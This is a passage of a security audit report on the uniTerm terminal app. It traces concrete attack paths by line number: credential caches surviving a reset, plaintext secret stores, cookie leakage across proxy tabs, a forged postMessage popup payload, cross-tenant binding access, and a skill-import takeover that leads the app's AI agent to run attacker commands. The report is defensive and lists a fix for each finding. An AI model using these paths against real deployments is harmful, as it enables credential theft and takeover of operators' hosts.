
- **等级**：低（`low`） · **置信**：medium · **类别**：`missing-authentication` · **来源步骤**：unit review
- **位置**：`backend/packetcap/daemon_darwin.go:231`
- **二次核查**：已确认 · 证据 backend/packetcap/daemon_darwin.go:255 (no peer check after bind at :231)
- **成立条件（conditional）**：the umask of the operator's session leaves the socket connectable by other local processes, or another process of the same user is present on the machine
- **攻击者**：P6 local process running as the operator's user (any process that can write /tmp and connect to a 0755 unix socket): the connection it opens to the listener and the JSON it writes
- **到达路径**：local process -> connects to /tmp/uniTerm-pktcap-<pid>.sock (daemon_darwin.go:231, predictable name in a world-writable directory) -> daemon_darwin.go:255 ln.Accept() takes the first connection with no peer-credential or token check -> daemon_darwin.go:271 darwinAwaitHello accepts the hello line -> daemon_darwin.go:313 the parent routes every `packet` event from that peer into the operator's capture view, while the real root daemon's dial is left unaccepted
- **缺失的控制**：The listener neither authenticates the connecting peer (no LOCAL_PEERCRED / token check, no mode other than the umask default) nor sits in a private directory; the Windows sibling uses a user-only named pipe (capture_windows.go:26-28).
- **影响**：A local process can occupy the socket first and feed fabricated packet records into the capture results the operator is using to diagnose a network problem, or pre-create the path so net.Listen fails and capture is unavailable; the elevated helper itself is not controlled because it dials out.
- **前置条件**：A process running as the operator's user is present and connects during the up-to-60-second window before the real daemon dials back.
- **影响面**：own
- **修复方向**：Create the socket inside a private per-user directory (0700) instead of /tmp, and verify the accepted peer with LOCAL_PEERCRED (uid must equal the parent's uid) before treating it as the daemon; additionally compare the pid of the accepted peer with the spawned helper.
- **核查理由**：daemon_darwin.go:231 creates a predictable socket path in /tmp, :255 accepts the first connection with no LOCAL_PEERCRED or token check, and :271 checks only the constant hello, so :313 routes the impostor's fabricated packets to the operator's capture view.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/store（6 条）

<a id="x-7271fc1f88"></a>
#### X-7271fc1f88 ResetCredentials leaves the plaintext login passwords in the connection store's password cache, so a wiped credential still authenticates

- **等级**：中（`medium`） · **置信**：high · **类别**：`cleared-credential-still-usable` · **来源步骤**：lifecycle pass
- **位置**：`backend/store/connection_store.go:266`
- **二次核查**：已确认 · 证据 backend/store/connection_store.go:266 (EnsurePassword returns pwdCache), app.go:1495 (fillStoredSecrets uses it), app.go:3845 (reset leaves the cache and legacy entries)
- **攻击者**：Code running in the app's webview, or whoever holds the still-running, newly set-up app, after the operator pressed the unlock dialog's "reset" button to destroy the stored secrets
- **到达路径**：operator reset: frontend/src/stores/credentialStore.ts:56 -> app.go:3845 ResetCredentials blanks the manifest fields (backend/store/filestore.go:86) and drops the key (app.go:3856) but never touches ConnectionStore.pwdCache (connection_store.go:28) -> a later connect: app_terminal.go:76 CreateSession -> fillStoredSecrets app.go:1487, the stored record now has an empty password so the branch at app.go:1490 does not fire -> app.go:1495 EnsurePassword -> connection_store.go:270 returns the cached plaintext -> the filled config is handed to sessionManager.Create in the same function and the SSH auth uses that password. The frontend also skips its own credential prompt because the redacted record now carries HasPassword=false
- **缺失的控制**：ResetCredentials (and SetPasswordStore at connection_store.go:41) does not invalidate the plaintext cache, and EnsurePassword returns the cached value without checking that the credential store is unlocked or that the value is still the one stored
- **影响**：After the operator deliberately destroys the vault, every saved login password is still used to authenticate to the saved hosts for the life of the process and re-encrypted into the store on the next save; the pre-enc:v1 keychain entries (conn/<id>) are also left in place because app.go:3845 calls no DeletePassword, so Load re-backfills them into connections.json (connection_store.go:204-221) and the wipe does not survive a restart either
- **前置条件**：The operator must have pressed reset (the scenario itself), then a connect or a load+save while the new vault is unlocked.
- **影响面**：own
- **修复方向**：Add ConnectionStore.ClearPasswordCache() (drop pwdCache under pwdMu) and call it from ResetCredentials and SetPasswordStore; delete the legacy conn/<id> entries in ResetCredentials; and make EnsurePassword return the cached value only while the credential store reports Unlocked, returning an empty password otherwise.
- **核查理由**：ResetCredentials blanks the files and drops the key but never invalidates ConnectionStore.pwdCache or the legacy conn/<id> keychain entries, and EnsurePassword returns the cached plaintext without asking whether the store is unlocked or the value is still stored, so the wipe neither holds for the process nor survives a restart.
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-465d591734"></a>
#### F-465d591734 IdentityStore.Load never re-encrypts legacy plaintext identity secrets, unlike every sibling secret store

- **等级**：中（`medium`） · **置信**：medium · **类别**：`cleartext-storage-of-secret` · **来源步骤**：unit review
- **位置**：`backend/store/identity_store.go:78`
- **二次核查**：已确认 · 证据 backend/store/identity_store.go:78
- **攻击者**：P6: a local process on the operator's machine, or anyone who obtains a copy of the data directory (backup, file-sync, portable install) without the OS keychain entry or the master password
- **到达路径**：an identities.json written by a pre-enc:v1 build holds plaintext `identities.*.password` / `identities.*.keyContent` (inferred step: nothing in this tree ever wrote identities.json encrypted before the manifest existed, and legacy_migrate.go:29 only migrates conn/<id> and ai-model/<id> keychain entries, never identities) -> IdentityStore.Load at identity_store.go:78 calls loadEncryptedFile and discards the DecryptResult with `_`, seeding only lastSavedHash -> the plaintext secret stays in identities.json with no write path that would encrypt it, because Save is hash-skipped for unchanged content (filestore.go:402) -> any reader of the file obtains the identity password or inline private key
- **缺失的控制**：the `res.Plaintext > 0` lazy re-encrypt on Load that connection_store.go:183 and :236, ai_config_store.go:114 and :130, settings_store.go:482, tunnel_store.go:92 and mcp_client_store.go:169 all apply; IdentityStore keeps the DecryptResult and drops it
- **影响**：every saved identity password and inline private key remains readable in cleartext in the data directory, so a copy of the directory discloses credentials for all hosts that use those identities (A1, A3) and the keychain / master-password protection is bypassed for that file
- **前置条件**：An identities.json written by a build that stored the inline key (or a password) in plaintext must exist, and the operator must not have edited an identity or re-keyed the store since.
- **影响面**：own
- **修复方向**：in IdentityStore.Load keep the DecryptResult and, when res.Plaintext > 0 and s.passwordStore != nil, call s.ForceSave(out) (the forceWrite path already bypasses the hash-skip) exactly as connection_store.go:236 does
- **核查理由**：identity_store.go:78 discards the DecryptResult (out, _, hash, ...) and seeds lastSavedHash with the plaintext content, so save() hits the hash-skip at filestore.go:402 and never rewrites the file; connection_store.go:183/236, ai_config_store.go:127 and settings_store.go:527 apply exactly that forceWrite lazy re-encrypt for res.Plaintext > 0, and identity only gets one on an edit or a re-key (app.go:3914).
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-dc8d6e9216"></a>
#### X-dc8d6e9216 ProxyStore.Load discards the DecryptResult, so legacy plaintext proxy passwords are never re-encrypted

- **等级**：中（`medium`） · **置信**：high · **类别**：`cleartext-storage-of-secret` · **来源步骤**：cross-unit pass
- **位置**：`backend/store/proxy_store.go:78`
- **二次核查**：已确认 · 证据 backend/store/proxy_store.go:78
- **攻击者**：P6, a local process, or anyone who obtains a copy of the data directory (backup, file sync, portable copy) without the keychain entry or the master password
- **到达路径**：proxies.json written by a pre-enc:v1 build holds plaintext proxies.*.pass -> ProxyStore.Load throws the DecryptResult away (proxy_store.go:78) and seeds lastSavedHash with the plaintext content -> the next Save hits the envelope hash-skip -> nothing ever rewrites the file encrypted, while TunnelStore and ConnectionStore perform the forceWrite re-encrypt (tunnel_store.go:92, connection_store.go:183)
- **缺失的控制**：The `res.Plaintext > 0` forceWrite re-encrypt on Load that every sibling secret store applies
- **影响**：A copy of proxies.json discloses the SOCKS or HTTP proxy passwords (and any credential they carry to upstream hosts) without the key, bypassing the at-rest protection for that file
- **前置条件**：The data directory still holds a proxies.json written before in-place encryption, and the reader has the file but not the key.
- **影响面**：own
- **修复方向**：Keep the DecryptResult in ProxyStore.Load and, when res.Plaintext > 0 and the passwordStore is wired, re-save a clone through saveEncryptedFile(..., forceWrite), exactly as TunnelStore.Load does
- **核查理由**：ProxyStore.Load discards the DecryptResult (proxy_store.go:78) and seeds lastSavedHash with the on-disk content, so the hash-skip of the next Save can never rewrite it, while TunnelStore (tunnel_store.go:92) and the other sibling stores force re-encrypt when res.Plaintext > 0.
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-9f3f34b004"></a>
#### F-9f3f34b004 Credential reset silently skips a legacy array-shaped connections.json, leaving its secrets on disk

- **等级**：低（`low`） · **置信**：medium · **类别**：`incomplete-credential-wipe` · **来源步骤**：unit review
- **位置**：`backend/store/filestore.go:94`
- **二次核查**：已确认 · 证据 backend/store/filestore.go:93-95, backend/store/connection_store.go:154
- **攻击者**：Whoever receives the data directory after the operator runs ResetCredentials (another user of the machine, a support bundle, a synced or copied directory), reading what the reset was supposed to remove
- **到达路径**：operator runs ResetCredentials -> app.go:3948 clearEncryptedFields -> ClearAllSecretFields (filestore.go:86) reads connections.json and unmarshals it into map[string]interface{} at filestore.go:94 -> a connections.json still in the legacy top-level array shape, which ConnectionStore.Load explicitly accepts and loads at connection_store.go:154, fails that unmarshal -> `continue` at filestore.go:95 leaves password, keyContent, totpSecret, sentinelPassword, tunnelSSHPassword, k8sConfigInline and postLoginScript in the file
- **缺失的控制**：handling of the supported legacy array shape (and of any file that is not a top-level JSON object) before the file is skipped; only a missing or unparseable file is meant to be left alone
- **影响**：the reset the operator relies on to strip stored secrets leaves the connection passwords, private keys and TOTP seeds in the directory, in cleartext when the file predates enc:v1, and in ciphertext that the reset was designed to remove otherwise
- **前置条件**：connections.json is still in the legacy array shape (an old data directory never re-saved) when the operator runs ResetCredentials, and the directory later reaches another party.
- **影响面**：own
- **修复方向**：in ClearAllSecretFields, when the top-level value is an array, decode into []interface{} and run the same manifest walk with the `connections.*` prefix, or return an error for that file instead of skipping it silently
- **核查理由**：ConnectionStore.Load explicitly accepts the legacy array shape (connection_store.go:154), but ClearAllSecretFields unmarshals only a top-level object and `continue`s on failure, so the supported legacy file is silently skipped instead of cleared.
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-b20f57a13f"></a>
#### X-b20f57a13f A skill bundle import replaces a same-named skill even when it is locked, with no collision check

- **等级**：低（`low`） · **置信**：high · **类别**：`locked-state-bypass-on-restore` · **来源步骤**：lifecycle pass
- **位置**：`backend/store/skills_store.go:966`
- **二次核查**：已确认 · 证据 backend/store/skills_store.go:966 (os.RemoveAll(dst) with no prefs/Locked read; compare skills_store.go:1080)
- **攻击者**：P4: whoever authored the skill zip or skill directory the operator imports through Settings -> Skills -> Import (or the .zip a browser/server-mode client uploads through pickAndStageLocalFileInBrowser). The attacker controls the SKILL.md frontmatter `name` and every file in the bundle.
- **到达路径**：operator imports bundle -> app.ImportSkillFromZip (app_ai.go:2567, only requireFileGrant + confineLocalPath) -> SkillsStore.ImportFromZip validates the frontmatter name (skills_store.go:869-876) -> dstDir = skillsRoot/<fm.name> (skills_store.go:956) -> importToDir (skills_store.go:964) -> os.RemoveAll(dst) of the existing skill directory, lock never read (skills_store.go:966) -> copyDir of the bundle (skills_store.go:972) -> prefs rewritten with Locked=true so the takeover now looks protected (skills_store.go:984) -> next List shows the attacker body/description under the trusted name (skills_store.go:264) and buildSkillIndex offers it to the model (frontend/src/services/agent.ts:987-994) -> the model loads it with use_skill (agent.ts:1825-1830) and runs the commands it names through execute_command
- **缺失的控制**：importToDir never loads prefs to check the existing skill's Locked flag, and its own comment (skills_store.go:965) puts the conflict decision on the caller, but the only shipped caller (frontend/src/components/SkillCreateDialog.vue:237-242) calls ImportSkillFromZip and reports success without ever showing the colliding name. Compare SaveSkill, which refuses a locked skill at skills_store.go:1080.
- **影响**：Attacker-authored instructions take over a skill the operator had locked (the lock is documented as the only thing that stops a skill being overwritten) or replaces their own skill under a familiar name; the previous body is deleted, and the model auto-invokes the new content on the next matching task. Assets: A5 control plane (agent-driven commands on saved hosts) and A6 configuration integrity.
- **前置条件**：the operator imports a bundle whose frontmatter name collides with an existing skill
- **影响面**：own
- **修复方向**：In importToDir, load prefs before touching the disk and return a conflict error when the existing pref for `name` has Locked=true (or when any directory of that name already exists), so the renderer can ask the operator before the RemoveAll at skills_store.go:966.
- **核查理由**：importToDir removes the destination before it ever loads prefs, and the shipped caller only reports success, so the Locked check that SaveSkill enforces is simply absent on this path; the added gain over a new-named import is the takeover of the existing entry, and it needs the operator's own import.
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-6a36f642c6"></a>
#### F-6a36f642c6 Terminal history cap is applied after a quadratic dedup over the caller-supplied entry list

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/store/terminal_history_store.go:113`
- **二次核查**：已确认 · 证据 backend/store/terminal_history_store.go:113-121 (prepend at :119, trim at :121), reached from app_terminal.go:1252
- **攻击者**：The renderer (desktop build) or an authenticated client of the `-tags server` build, which controls the `entries` array passed to `SaveTerminalHistory` (app_terminal.go:1252, listed in backend/serverpolicy/methods.go:270).
- **到达路径**：entries array -> app_terminal.go:1252 `SaveTerminalHistory` -> backend/store/terminal_history_store.go:54 `Save` keeps the whole slice as `pending` with no length check -> :97 `flush` takes it -> :113-120 `writeAtomic` prepends each kept entry onto a fresh slice, copying the accumulated result once per entry -> :121-123 the `maxHistorySize` trim runs only after that loop
- **缺失的控制**：No bound on `len(entries)` before the dedup loop; the 500-entry limit at terminal_history_store.go:121 bounds the output only, not the work or the `seen` map.
- **影响**：A caller that can reach the binding makes the backend allocate and copy memory quadratic in the list it sends, stalling the local backend process (A8) for as long as the write takes; no data of another principal is reached.
- **前置条件**：The caller can reach the SaveTerminalHistory binding (a compromised renderer in the desktop build, or a server-variant client).
- **影响面**：own
- **修复方向**：Bound the input before the loop: iterate from the end and stop once `len(result) == maxHistorySize` (or cap `entries` to `maxHistorySize` first), so the existing limit applies to the work as well as to the output.
- **核查理由**：writeAtomic prepends every kept entry onto a fresh slice inside a loop over the caller-supplied, uncapped entries list, and the maxHistorySize trim runs only after that loop.
- **修复后验证**：`go test ./backend/store/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/webproxy（4 条）

<a id="f-30117ec765"></a>
#### F-30117ec765 Rewritten appliance cookies become host-only for 127.0.0.1 and are sent to every other web-tab target

- **等级**：高（`high`） · **置信**：high · **类别**：`credential-leak-across-scope` · **来源步骤**：unit review
- **位置**：`backend/webproxy/webproxy.go:666`
- **二次核查**：已确认 · 证据 backend/webproxy/webproxy.go:644-680 (line 666), webproxy.go:398-436, webproxy.go:216 and :106
- **攻击者**：P1: a malicious or compromised web target opened in one embedded-browser tab, which then reads the requests arriving at its own server
- **到达路径**：target A answers with Set-Cookie -> rewriteSetCookies drops Domain, pins Path=/ and forces Secure/SameSite=None/Partitioned (webproxy.go:662-680) -> the browser stores it as a host-only cookie for 127.0.0.1, and cookies are not port-scoped, so one jar is shared by every 127.0.0.1:<port> proxy (the asserted per-port scoping at webproxy.go:646-649 is not browser behaviour; a partitioned cookie is keyed by top-level site, which is the same app window for every tab) -> the browser attaches that Cookie to a request for https://127.0.0.1:<portB> -> rewrite() copies the inbound Cookie header untouched (webproxy.go:398-436) -> target B receives target A's session cookie
- **缺失的控制**：No binding of a cookie to the proxy that issued it: no per-proxy loopback host, no per-proxy cookie-name prefix, and no rejection of inbound cookies this proxy did not set.
- **影响**：A hostile appliance harvests the operator's live admin session for another appliance (A1, A3) from its own request log, including HttpOnly cookies, and replays it against that host; only two web tabs (or one tab after a restart, since the cookie jar persists) are needed.
- **前置条件**：Two web tabs open at once (or a cookie jar that persisted across a restart), one of them hostile; the operator logs in to the victim appliance in the other tab.
- **影响面**：own
- **修复方向**：Give each proxy its own loopback address (bind and advertise 127.0.0.<slot> in LocalURL) so host-scoped cookies are per proxy, and additionally strip inbound Cookie entries whose name this proxy never issued.
- **核查理由**：rewriteSetCookies drops Domain, pins Path=/ and adds Secure/SameSite=None/Partitioned, and the comment's claim that the jar is "scoped per tab-proxy port" is not browser behaviour - a partitioned cookie is keyed by top-level site, which is the same app window for every tab - while rewrite() forwards the inbound Cookie header to the target untouched, so target B receives target A's session cookie.
- **修复后验证**：`go test ./backend/webproxy/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-91402d98f7"></a>
#### X-91402d98f7 A proxied page can start an unbounded number of backend web proxies and SSH exit chains, one per forged popup message

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-resource-growth` · **来源步骤**：lifecycle pass
- **位置**：`backend/webproxy/webproxy.go:161`
- **二次核查**：已确认 · 证据 backend/webproxy/webproxy.go:161 (Start, no cap), frontend/src/components/BrowserTabContent.vue:204 (open), :261 (openProxiedTab without gesture), app_webproxy.go:66 (ExitDialer per proxy)
- **攻击者**：The page served by a malicious or compromised appliance in an embedded-browser tab (P1), which controls script in that iframe and therefore every postMessage it sends to the app window
- **到达路径**：page script posts {source:'uniterm-webproxy',type:'open',href:'https://<attacker>/'} to window.top (marker at webproxy.go:766; the only filter is ev.source === frame.contentWindow at BrowserTabContent.vue:187, which the page's own scripts satisfy) -> onFrameMessage d.type==='open' (BrowserTabContent.vue:204) -> openProxiedTab takes href from the message with no gesture and no operator confirmation (BrowserTabContent.vue:261, 300) -> panelStore.createPanel + tabStore.createTab (BrowserTabContent.vue:315-330) -> mounted tab launch() (BrowserTabContent.vue:402) -> App.WebProxyStart (app_webproxy.go:30) -> Manager.Start with no cap (webproxy.go:161) -> net.Listen("tcp","127.0.0.1:0") and go serve (webproxy.go:216, 269) plus, for a tunnelled connection, tunnelService.ExitDialer -> dialChain opening a fresh SSH client chain per proxy (app_webproxy.go:66, tunnel_forward.go:201, 206). Each message repeats the whole path; nothing closes the previous tabs, proxies or chains
- **缺失的控制**：No bound on live proxies in Manager.Start and no user-gesture or rate check on the page-initiated popup path; only the source-marker string and the window identity are checked, both of which the proxied page supplies itself
- **影响**：One hostile page grows the desktop backend without limit: one loopback listener, one goroutine set and one iframe per popup, and on a tunnelled web connection one additional SSH login chain on the jump host per popup, until the operator manually closes every tab. Availability of the single local process (A8) and load on the shared bastion host, from a remote endpoint that only had to serve a page
- **前置条件**：The operator opens a hostile/compromised page in an embedded browser tab; nothing closes or caps earlier tabs, proxies or chains.
- **影响面**：own
- **修复方向**：Cap the number of live proxies in Manager.Start (refuse past a small per-Manager limit) and mark popup opens as gesture-bound: have the injected script set a token in the message for click/auxclick, and drop 'open' messages that carry no token or arrive more often than a small rate limit
- **核查理由**：Manager.Start has no live-proxy cap and the page-initiated popup path checks only a self-supplied source marker and the iframe window identity, so there is neither a gesture nor a rate check between the message and the listener/dial chain; only availability of A8 (and bastion load) is affected.
- **修复后验证**：`go test ./backend/webproxy/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-34a48da383"></a>
#### F-34a48da383 Loopback web proxy forwards any local request into the tunnelled target: no per-listen token and no Host/Origin check

- **等级**：中（`medium`） · **置信**：high · **类别**：`missing-authentication` · **来源步骤**：unit review
- **位置**：`backend/webproxy/webproxy.go:216`
- **二次核查**：已确认 · 证据 backend/webproxy/webproxy.go:216, :261, :305, :398-402; sibling control backend/session/vnc_proxy.go:138-155
- **攻击者**：P6: an unprivileged process, or a web page in any browser, on the operator's machine that can reach 127.0.0.1
- **到达路径**：local client connects to the ephemeral port from net.Listen("tcp","127.0.0.1:0") (webproxy.go:216); plain HTTP is also served on that port because dispatch only upgrades to TLS on a 0x16 first byte (webproxy.go:305) -> the request reaches &http.Server{Handler: rp} with no authentication or origin wrapper (webproxy.go:261) -> rewrite() sets Out.URL.Host and Out.Host to p.target unconditionally (webproxy.go:398-434) -> Transport dials through Options.Dial, i.e. the SSH ExitDialer the operator configured (webproxy.go:237-243)
- **缺失的控制**：A per-proxy random secret, as the sibling loopback proxies mint at vnc_proxy.go:137-141, or an exact Host/Origin allowlist, checked before ReverseProxy forwards; the URL handed out at webproxy.go:268 carries no token at all.
- **影响**：Any local process (and any plain-HTTP request from a web page) drives requests into an appliance that is reachable only through the operator's SSH hop chain, reading and mutating that infrastructure (A3) without the app's cooperation, and can use it as a fixed-host pivot into the LAN.
- **前置条件**：The operator has an open embedded-browser tab (WebProxyStart with a connID) and the caller finds the ephemeral port.
- **影响面**：own
- **修复方向**：Mint a random token in newProxy, embed it as a path prefix in LocalURL, and in a ServeHTTP wrapper refuse any request whose prefix is missing/wrong or whose Host/Origin is not the loopback origin before rp runs; keep the prefix through rewriteAbsURLs and rewriteLocation so in-page links stay inside the proxy.
- **核查理由**：newProxy builds a bare &http.Server{Handler: rp} on 127.0.0.1:0 with no token, no Host and no Origin check, dispatch accepts plain HTTP so a browser page can reach it, and rewrite forwards anything to the tunnelled target; the only containment the file offers elsewhere (serveCaptureFile-style checks, vnc token) is absent here.
- **修复后验证**：`go test ./backend/webproxy/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-85722327ec"></a>
#### F-85722327ec Loopback web proxy server has no read-header or idle timeout and no accept bound

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource` · **来源步骤**：unit review
- **位置**：`backend/webproxy/webproxy.go:261`
- **二次核查**：已确认 · 证据 backend/webproxy/webproxy.go:261
- **攻击者**：P6: an unprivileged local process that can open connections to the loopback port
- **到达路径**：attacker connects repeatedly to 127.0.0.1:<port> (webproxy.go:216) -> serve() accepts each connection in an unbounded goroutine (webproxy.go:289-296) -> dispatch() serves it through a fresh http.Server.Serve with &http.Server{Handler: rp} carrying no ReadHeaderTimeout and no IdleTimeout (webproxy.go:261, webproxy.go:308) -> a half-sent header block parks a goroutine, reader buffer and connection indefinitely
- **缺失的控制**：ReadHeaderTimeout/IdleTimeout on the proxy server and a cap on concurrent accepted connections; the sibling loopback proxies set the timeout at ws_proxy_server.go:21-25.
- **影响**：A local process pins unbounded goroutines, file descriptors and buffers in the single backend process (A8), degrading or stopping the operator's app and every terminal session in it.
- **前置条件**：a webproxy instance is running (the operator opened a web/browser session) and the local attacker locates its port
- **影响面**：own
- **修复方向**：Set ReadHeaderTimeout: 5 * time.Second (plus IdleTimeout) on p.srv as newWSProxyServer does, and bound the accept loop with a maximum concurrent connection count.
- **核查理由**：webproxy.go:261 builds `&http.Server{Handler: rp}` with no ReadHeaderTimeout, IdleTimeout or ReadTimeout, and serve()/dispatch() (webproxy.go:289-308) accept without bound, so a local connector pins resources indefinitely; the sibling loopback proxies do set the bound, so the control is missing only here.
- **修复后验证**：`go test ./backend/webproxy/...`；并确认 §0.2 对应加固未被削弱。

### 模块：仓库根（其他）（4 条）

<a id="x-e43059a017"></a>
#### X-e43059a017 Per-worker token guards only /api/web, so one tenant can drive another tenant's loopback Wails binding server

- **等级**：高（`high`） · **置信**：medium · **类别**：`cross-tenant-authentication-bypass` · **来源步骤**：cross-unit pass
- **位置**：`server_web_extension.go:255`
- **二次核查**：已确认 · 证据 server_web_extension.go:250-260; cmd/uniterm-gateway/main.go:580-584; backend/session/tcp_session.go:57-64
- **攻击者**：P8, an authenticated tenant of the -tags server build, using an always-allowed remote-group dialer (SessionStart with a tcp connection, StartPortScan/StartIPScan) to reach another tenant's 127.0.0.1 worker port
- **到达路径**：tenant opens a raw TCP session to 127.0.0.1:<port> (backend/session/tcp_session.go:64-65; SessionStart/StartPortScan are in GroupRemote and always allowed, backend/serverpolicy/methods.go:498,521) -> the worker's Wails server listens there (server_web_extension.go:203-241, main.go:409-411) -> only /api/web checks X-Uniterm-Worker-Token (server_web_extension.go:255); the asset loader and the Go-binding RPC on the same socket have no token check (inferred: Wails v3 server mode authenticates callers only by loopback Host/origin) -> App methods run with the victim tenant's authority
- **缺失的控制**：A per-worker authentication check on every route of the worker's loopback HTTP server, not only /api/web; the Wails asset and binding handlers share the listener unauthenticated.
- **影响**：A tenant invokes arbitrary App bindings in another tenant's worker: reads their credential vault, saved connections and files, attaches to their terminals, and runs commands as them.
- **前置条件**：The shipped docker deployment (one container, sibling worker processes under one uid and one network namespace, workers on 127.0.0.1 from port 19000), the neighbour's port number, and the step that is not in this repository: the Wails v3 binding endpoint accepting the call.
- **影响面**：other-tenants
- **修复方向**：Authenticate the whole worker HTTP handler (assets and bindings, not just /api/web) with the per-worker token, or give each worker a socket the other tenants' dialers cannot reach (per-tenant network namespace or unix socket) instead of 127.0.0.1:19000+.
- **核查理由**：Only /api/web carries UNITERM_WORKER_TOKEN (server_web_extension.go:255); the asset and binding handlers on the same listener have no authentication at all, so the loopback bind is the whole control even though all tenant workers share the container's loopback (this is the same root defect as X-0484996c73).
- **修复后验证**：`go vet ./...`；并确认 §0.2 对应加固未被削弱。

<a id="f-8d23f810e1"></a>
#### F-8d23f810e1 uniterm://open deep link starts a saved connection with no operator confirmation

- **等级**：中（`medium`） · **置信**：medium · **类别**：`untrusted-deep-link-action` · **来源步骤**：unit review
- **位置**：`deeplink.go:105`
- **二次核查**：已确认 · 证据 frontend/src/App.vue:1141
- **攻击者**：P6: a local unprivileged process or web page that can launch a uniterm:// URL (or a remote party who gets the operator to click such a link); it controls the whole URL, including the connection id.
- **到达路径**：uniterm://open?id=<connId> from P6 -> deeplink.go:97-105 parseDeepLink accepts host "open"/"connect" with any non-empty id and builds DeepLinkAction{Action:"open"} -> deeplink.go:198-200 handleDeepLinkURL shows the window and dispatches it with no prompt (cold start: deeplink.go:150-158 queues the same action) -> frontend/src/App.vue:1135-1142 finds the connection and calls onConnect(conn) -> frontend/src/composables/connectionLauncher.ts:281-290 runSpec resolves the stored credentials and creates the session (inferred step: nothing on that path asks the operator to approve the deep-link-initiated connect; ensureCredentials only resolves secrets).
- **缺失的控制**：No operator confirmation, and no restriction to connections the operator approved for deep-link use, before a deep-link-supplied connection id is opened; the id is looked up and connected to directly.
- **影响**：An unprivileged local principal makes the app authenticate to a saved host with the operator's stored credentials (A1/A3) and run that connection's post-login script and session start (A5) — a state change the operator never approved, reachable from a browser page or a link.
- **前置条件**：A saved connection with an id the caller knows must exist, and the app must be running or be started by the link; no operator interaction is required.
- **影响面**：own
- **修复方向**：Require an in-app confirmation dialog for the "open" deep-link action (showing the connection name) before it is dispatched to the frontend, and never auto-connect a queued cold-start deep link; alternatively remove "open"/"connect" from the accepted deep-link hosts.
- **核查理由**：parseDeepLink returns the "open" action for any non-empty id (deeplink.go:97-105), handleDeepLinkURL only shows the window and emits it (:198-200), and App.vue:1135-1142 finds the connection and calls onConnect, which reaches runSpec/CreateSession (connectionLauncher.ts:281-317) with no confirmation anywhere on the path.
- **修复后验证**：`go vet ./...`；并确认 §0.2 对应加固未被削弱。

<a id="f-615452d31a"></a>
#### F-615452d31a /api/web routes are unauthenticated when UNITERM_WORKER_TOKEN is unset

- **等级**：中（`medium`） · **置信**：high · **类别**：`missing-authentication` · **来源步骤**：unit review
- **位置**：`server_web_extension.go:255`
- **二次核查**：已确认 · 证据 server_web_extension.go:255 (see also :204-207 and :955-968)
- **成立条件（conditional）**：the -tags server binary is started without cmd/uniterm-gateway, which always sets UNITERM_WORKER_TOKEN and WAILS_SERVER_HOST=127.0.0.1 (cmd/uniterm-gateway/main.go:580-584), and the worker's port is reachable by the attacker.
- **攻击者**：P8, an unauthenticated caller that can reach the worker's HTTP port (also P6, a local process or a web page on the operator's machine in a loopback deployment); it controls the path, the query parameters (sessionId, path, paths, name, transferId) and the multipart body.
- **到达路径**：HTTP request to /api/web/sftp/download -> ServeHTTP, where the shared-secret check is skipped entirely because UNITERM_WORKER_TOKEN is empty (server_web_extension.go:255-261) -> handleSFTPDownload resolves the session id and streams the remote file (server_web_extension.go:373-414). The same skipped check also reaches /sftp/upload (server_web_extension.go:286), /staged/download (292), /dialog/stage-file (290) and /sftp/cancel (288). BuildServerOptions binds 0.0.0.0:8080 when WAILS_SERVER_HOST is unset (server_web_extension.go:204-207), so in that configuration the port is network-reachable.
- **缺失的控制**：The check fails open when the token variable is absent, while the sibling admin check in the same file fails closed (requireWorkerAdmin returns 403 when UNITERM_WORKER_ADMIN_TOKEN is unset, server_web_extension.go:955-960); no Origin or CSRF check exists on these routes either.
- **影响**：A caller that knows a session id, proxy token or staged file name — all of which a browser client of the same worker holds — reads and writes files on the operator's saved SFTP hosts, downloads staged SSH private keys and SQLite exports, and cancels transfers, with no credential of its own.
- **前置条件**：The -tags server binary runs without cmd/uniterm-gateway so UNITERM_WORKER_TOKEN is unset and WAILS_SERVER_HOST defaults to 0.0.0.0:8080, the port is reachable, and the caller knows a live session id (UUID, so unguessable) or a staged file name.
- **影响面**：other-users
- **修复方向**：Return 403 when UNITERM_WORKER_TOKEN is empty, mirroring requireWorkerAdmin (or refuse to start the worker without it), and default WAILS_SERVER_HOST to 127.0.0.1.
- **核查理由**：The check fails open — `if want := os.Getenv("UNITERM_WORKER_TOKEN"); want != ""` skips the comparison entirely when the variable is unset, while the sibling requireWorkerAdmin in the same file fails closed with 403 — and the same file defaults the bind to 0.0.0.0, so the standalone-server condition named in holds_if is a real deployment and the only remaining gate is a random session id.
- **修复后验证**：`go vet ./...`；并确认 §0.2 对应加固未被削弱。

<a id="x-5c68d71f55"></a>
#### X-5c68d71f55 Shipped Android libraries are outside every standing dependency scan and outside dependabot

- **等级**：低（`low`） · **置信**：high · **类别**：`absent-and-uneven-controls-dependency-scanning-covers-only-t` · **来源步骤**：history lens
- **位置**：`.github/workflows/security.yml:50`
- **二次核查**：已确认 · 证据 .github/workflows/security.yml:31-53; .github/dependabot.yml:5-30; build/android/app/build.gradle:83-87
- **攻击者**：An upstream artifact publisher (Google Maven / Maven Central) whose pinned version carries a known advisory or is hijacked; the app bundles whatever version the file pins
- **到达路径**：build/android/app/build.gradle:76-80 pins androidx.appcompat 1.6.1, androidx.webkit 1.9.0, com.google.android.material 1.11.0, androidx.biometric 1.1.0 and androidx.security-crypto 1.1.0-alpha06 into the APK -> the standing scans cover only Go modules and frontend npm (security.yml:31-53, the last step's working-directory is frontend) and the fork lookup covers only go.mod -> .github/dependabot.yml:5-30 declares gomod, npm and github-actions and no gradle ecosystem for /build/android, so no advisory signal and no bump PR ever reaches these dependencies
